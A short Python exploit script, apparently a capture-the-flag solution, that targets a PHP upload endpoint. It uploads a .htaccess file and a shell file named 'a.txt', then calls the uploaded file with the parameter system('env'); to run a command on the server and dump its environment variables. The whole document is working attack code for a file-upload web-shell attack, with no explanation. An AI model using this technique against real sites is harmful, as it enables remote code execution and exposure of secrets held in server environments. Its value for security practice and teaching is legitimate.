import requests

target = "http://127.0.0.1:41356"

proxies = {
    "http": "http://172.23.80.1:8083"
}
proxies = None

def upload(filename):
    url = target + "/upload.php"
    headers = {
        "Host" : "uploaderrr.com"
    }
    with open(filename) as f:
        files = {
            "userfile": (filename, f)
        }
        resp = requests.post(url=url, headers=headers, files=files, proxies=proxies)
    print(resp.text)
        
def getshell(filename):
    url = target + "/uploads/" + filename
    headers = {
        "Host": "whuctf2025.com"
    }
    params = {
        "0": "system('env');"
    }
    resp = requests.get(url=url, headers=headers, params=params, proxies=proxies)
    print(resp.text)

shell_name = "a.txt"
upload(".htaccess")
upload(shell_name)

getshell(shell_name)